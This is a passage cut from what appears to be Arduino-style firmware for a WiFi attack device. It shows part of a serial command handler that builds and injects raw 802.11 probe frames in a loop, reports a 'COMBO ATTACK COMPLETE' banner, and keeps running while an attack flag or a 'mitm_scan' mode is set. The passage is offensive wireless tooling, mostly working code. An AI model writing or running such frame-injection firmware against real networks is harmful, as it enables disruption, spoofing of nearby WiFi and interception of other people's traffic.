          uint8_t frame[32];
          build_probe_frame(frame, ssid);
          send_raw_frame(frame, 12 + 2 + strlen(ssid));
          if (i % 20 == 0) delay(2);
        }
        Serial.printf("[+] Probes sent in %dms\n", millis() - start);
        Serial.println("\n========================================");
        Serial.println("  COMBO ATTACK COMPLETE");
        Serial.println("========================================");
        Serial.println("ready> ");
      }
      else if (strlen(p) > 0) {
        Serial.printf("[?] Unknown command: %s\n", p);
        Serial.println("ready> ");
      }
      else {
        Serial.println("ready> ");
      }
      cmd_idx = 0;
    }
    else if (cmd_idx < CMD_BUF_SIZE - 1) {
      cmd_buf[cmd_idx++] = c;
    }
  }
  
  if (attack_running && strcmp(current_mode, "mitm_scan") != 0) { yield(); }
}
